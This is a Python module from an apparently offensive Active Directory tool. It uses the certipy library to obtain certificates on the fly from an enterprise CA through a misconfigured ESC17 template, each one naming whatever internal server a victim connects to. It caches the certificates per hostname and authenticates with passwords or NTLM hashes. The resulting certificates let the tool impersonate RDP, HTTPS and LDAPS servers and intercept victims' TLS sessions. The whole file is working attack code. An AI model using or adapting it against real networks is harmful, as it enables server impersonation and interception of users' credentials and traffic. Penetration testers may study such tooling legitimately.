# -*- coding: utf-8 -*-
"""On-the-fly ESC17 certificate generation via the certipy **library** (no subprocess).

Used by the RDP "range" mode: when a victim connects to a given RDP server, we ask the
enterprise CA in real time for a Server-Auth certificate carrying that server's FQDN as
a DNS SAN (ESC17 template), then use it to terminate the TLS.

Multi-version robustness
------------------------
certipy's internal API changes between versions (``Req`` class in 4.x -> ``Request`` in
5.x, shifting signatures for ``Request.__init__`` / ``Target.from_options``). Rather than
coding against these internal symbols, we reuse **certipy's own argument parser**: we
pass it exactly the same command line as the CLI (``req -u ... -dns ...``), in process.
certipy itself maps flag -> dest and runs its ``entry()``. We therefore stay
version-independent, without ever launching the binary.

The produced .pfx is retrieved by scanning the output directory (the exact naming varies
between versions, so we pick the most recent .pfx).
"""
import glob
import os
import sys
import threading
import time

from .logging_utils import log

# certipy touches global state (logging, sometimes the CWD) and is not guaranteed
# thread-safe, so we serialize all requests.
_LOCK = threading.Lock()


def _load_req_parser():
    """Build an argparse parser containing only certipy's ``req`` subcommand.

    Returns (parser, entry_fn). ``entry_fn`` is the execution function in 5.x
    (add_subparser returns ``(name, entry)``). In 4.x it is None and the entry point
    is retrieved via ``options.func`` (set_defaults). Raises ImportError if certipy is
    absent.
    """
    import argparse

    # certipy 5.x: separate parsers (lazy import of commands.req -> no failure here).
    # certipy 4.x: add_subparser directly in commands.req.
    try:
        from certipy.commands.parsers import req as reqparser
    except ImportError:
        from certipy.commands import req as reqparser

    add = getattr(reqparser, "add_subparser", None)
    if add is None:
        raise RuntimeError("add_subparser not found in certipy req module "
                           "(incompatible version)")

    parser = argparse.ArgumentParser(prog="adecrypt-certreq", add_help=False)
    sub = parser.add_subparsers(dest="action")
    result = add(sub)                          # 5.x -> (NAME, entry), 4.x -> None
    entry_fn = result[1] if isinstance(result, tuple) and len(result) == 2 else None
    return parser, entry_fn


def _init_certipy_logger():
    """Initialize certipy's internal logger (otherwise its errors are silent)."""
    try:
        from certipy.lib import logger as _cplogger
        _cplogger.init()
    except Exception:
        pass


def _build_argv(*, user, hashes, password, dc_ip, ca_target, ca, template, dns,
                out, dcom, extra):
    argv = ["req", "-u", user]
    if hashes:
        argv += ["-hashes", hashes]
    if password:
        argv += ["-p", password]
    if password is None and not hashes:
        argv += ["-no-pass"]
    argv += ["-dc-ip", dc_ip, "-target", ca_target, "-ca", ca,
             "-template", template, "-dns", dns, "-out", out]
    if dcom:
        argv += ["-dcom"]
    if extra:
        argv += list(extra)
    return argv


def _safe_name(dns):
    """Safe file basename for a FQDN (certipy 5.x already replaces '/')."""
    return dns.replace("/", "_").replace("\\", "_")


def pfx_path(out_dir, dns):
    """On-disk path of the .pfx for this DNS name (persistent between runs)."""
    return os.path.join(out_dir, _safe_name(dns) + ".pfx")


def request_pfx(*, user, dc_ip, ca_target, ca, template, dns, out_dir,
                hashes=None, password=None, dcom=True, extra=None, timeout=60):
    """Request an ESC17 cert (DNS SAN = ``dns``) and return the path of the generated .pfx.

    All CA parameters are fixed (provided on the adecrypt CLI). Only ``dns`` varies from
    one RDP server to another. Raises RuntimeError if certipy fails / .pfx not found.
    """
    os.makedirs(out_dir, exist_ok=True)
    safe = _safe_name(dns)
    # IMPORTANT: certipy 5.x "sanitizes" -out by replacing '/' with '_', so if we pass
    # a path it writes an odd file in the CWD. We therefore pass a BASENAME without a
    # slash. certipy then writes "<safe>.pfx" in the CWD, which we retrieve and move.
    out_name = safe
    dest = os.path.join(out_dir, safe + ".pfx")

    with _LOCK:
        _init_certipy_logger()
        parser, entry_fn = _load_req_parser()
        argv = _build_argv(user=user, hashes=hashes, password=password, dc_ip=dc_ip,
                           ca_target=ca_target, ca=ca, template=template, dns=dns,
                           out=out_name, dcom=dcom, extra=extra)
        # certipy does a blocking input() if the file exists, so clean up beforehand.
        for stale in (out_name + ".pfx", out_name + ".crt", dest):
            try:
                os.remove(stale)
            except OSError:
                pass
        log.info("[CERTIPY] req -dns %s (template=%s, ca=%s) via lib", dns, template, ca)
        try:
            opts = parser.parse_args(argv)
        except SystemExit as e:                     # argparse -> unknown flags/version
            raise RuntimeError(f"certipy argument parsing failed (code {e.code}) "
                               f"-- incompatible certipy version?") from None
        func = entry_fn or getattr(opts, "func", None)
        if func is None:
            raise RuntimeError("certipy req: no 'entry' function bound (version?)")

        before = time.time() - 1                     # margin: files created from here on
        try:
            func(opts)                               # = certipy entry(): request + writes the .pfx
        except SystemExit as e:
            if e.code not in (0, None):
                raise RuntimeError(f"certipy req exited (code {e.code}) -- see certipy "
                                   f"logs above") from None
        except Exception as e:
            raise RuntimeError(f"certipy req failed: {e}") from e

        produced = _find_pfx(out_name, out_dir, before)
        if not produced:
            raise RuntimeError(f"no .pfx produced for {dns} (did the request succeed? "
                               f"template/CA/rights correct?)")
        if os.path.abspath(produced) != os.path.abspath(dest):
            try:
                os.replace(produced, dest)           # move the .pfx into out_dir
            except OSError:
                dest = produced                      # failing that, keep the original location
    log.info("[CERTIPY] .pfx obtained -> %s", dest)
    return dest


def _find_pfx(out_name, out_dir, since):
    """Locate the .pfx certipy just wrote (CWD, out_dir), otherwise the most recent one."""
    for cand in (out_name + ".pfx",
                 os.path.join(os.getcwd(), out_name + ".pfx"),
                 os.path.join(out_dir, out_name + ".pfx")):
        if os.path.isfile(cand):
            return cand
    # fallback: the most recent .pfx created after `since` (CWD + out_dir), including hidden files
    pool = (glob.glob("*.pfx") + glob.glob(".*.pfx")
            + glob.glob(os.path.join(out_dir, "*.pfx")))
    pool = [p for p in pool if os.path.getmtime(p) >= since]
    return max(pool, key=os.path.getmtime) if pool else None


class CertCache:
    """Cache ``fqdn -> SSLContext``: generates an ESC17 cert on the fly (once per FQDN).

    Shared by all modes (HTTPS via SNI, RDP/LDAPS via IP->FQDN). Thread-safe. Failures
    are memoized (``False``) so as not to retry on every connection.
    """
    def __init__(self, ca, out_dir, alpn=None, allow_suffixes=None):
        self.ca = dict(ca)
        self.out_dir = out_dir
        self.alpn = alpn
        # allowed internal suffixes (e.g. "esc17.local"). Empty = allow everything.
        self.allow = tuple(s.lower().strip().lstrip("*.").rstrip(".")
                           for s in (allow_suffixes or ()) if s.strip())
        self._cache = {}                       # fqdn -> SSLContext | False
        self._lock = threading.Lock()

    def is_internal(self, fqdn):
        """Is the FQDN within the internal scope (allowed suffix)?"""
        if not self.allow:
            return True
        fqdn = fqdn.lower().rstrip(".")
        if "." not in fqdn:                     # single-label name = internal (never external)
            return True
        return any(fqdn == s or fqdn.endswith("." + s) for s in self.allow)

    def context(self, fqdn):
        if not fqdn:
            return None
        fqdn = fqdn.lower().rstrip(".")
        with self._lock:
            if fqdn in self._cache:
                return self._cache[fqdn] or None
            if not self.is_internal(fqdn):      # external -> do NOT query the CA
                log.debug("[CERT] %s outside internal scope -> ignored", fqdn)
                self._cache[fqdn] = False
                return None
            from .certs import context_from_pfx     # late: avoids the circular import
            # 1) reuse the already-generated .pfx (persistent, no new CA request)
            existing = pfx_path(self.out_dir, fqdn)
            if os.path.isfile(existing):
                try:
                    ctx = context_from_pfx(existing, alpn=self.alpn)
                    log.info("[CERT] %s: cert reused (%s) -- no CA request",
                             fqdn, os.path.basename(existing))
                    self._cache[fqdn] = ctx
                    return ctx
                except Exception as e:
                    log.warning("[CERT] %s: existing .pfx unreadable (%s) -> regenerating",
                                fqdn, e)
            # 2) otherwise: request from the CA (only once, then persisted to disk)
            try:
                pfx = request_pfx(dns=fqdn, out_dir=self.out_dir, **self.ca)
                ctx = context_from_pfx(pfx, alpn=self.alpn)
            except Exception as e:
                log.error("[CERTIPY] ESC17 cert for %s failed: %s", fqdn, e)
                ctx = False
            self._cache[fqdn] = ctx
            return ctx or None


def cache_from_args(args, out_dir, alpn=None):
    """Build a CertCache from the common ``--ca-*`` CLI options.

    Returns None if the user has not enabled dynamic mode (no --ca-user). Exits cleanly
    (SystemExit) with a clear message if parameters are missing.
    """
    if getattr(args, "ca_user", None) is None:
        return None
    ok, msg = selftest()
    if not ok:
        sys.exit(f"[!] dynamic generation impossible: {msg}")
    required = (("--ca-dc-ip", args.ca_dc_ip), ("--ca-host", args.ca_host),
                ("--ca-name", args.ca_name), ("--ca-template", args.ca_template))
    missing = [flag for flag, val in required if not val]
    if missing:
        sys.exit("[!] dynamic mode: missing CA options: " + ", ".join(missing))
    if not args.ca_hashes and not args.ca_password:
        sys.exit("[!] provide --ca-hashes or --ca-password (auth to the CA)")
    ca = dict(user=args.ca_user, dc_ip=args.ca_dc_ip, ca_target=args.ca_host,
              ca=args.ca_name, template=args.ca_template, hashes=args.ca_hashes,
              password=args.ca_password, dcom=not args.ca_no_dcom)
    # Internal scope: --ca-dns-suffix if provided, otherwise the domain from --ca-user
    # (the part after @). Avoids querying the CA for google/microsoft/etc.
    if getattr(args, "ca_dns_suffix", None):
        suffixes = [s.strip() for s in args.ca_dns_suffix.split(",") if s.strip()]
    elif "@" in args.ca_user:
        suffixes = [args.ca_user.split("@", 1)[1]]
    else:
        suffixes = []
    log.info("[CERT] ESC17 dynamic mode: on-the-fly cert (template=%s, ca=%s, "
             "internal=%s) -> %s", args.ca_template, args.ca_name,
             ",".join(suffixes) or "ALL", out_dir)
    if not suffixes:
        log.warning("[CERT] no internal scope defined -> cert requested for ALL "
                    "names (noisy). Provide --ca-dns-suffix esc17.local or a --ca-user "
                    "user@domain.")
    return CertCache(ca, out_dir, alpn=alpn, allow_suffixes=suffixes)


def selftest():
    """Just checks that certipy is importable and that the 'req' parser builds.
    (No network request.) Returns (ok: bool, message: str)."""
    try:
        _load_req_parser()
    except ImportError:
        return False, ("certipy not found: pip install certipy-ad in the adecrypt "
                       "venv (required for on-the-fly cert generation)")
    except Exception as e:
        return False, f"certipy present but 'req' parser not buildable: {e}"
    return True, "certipy OK (req parser built)"
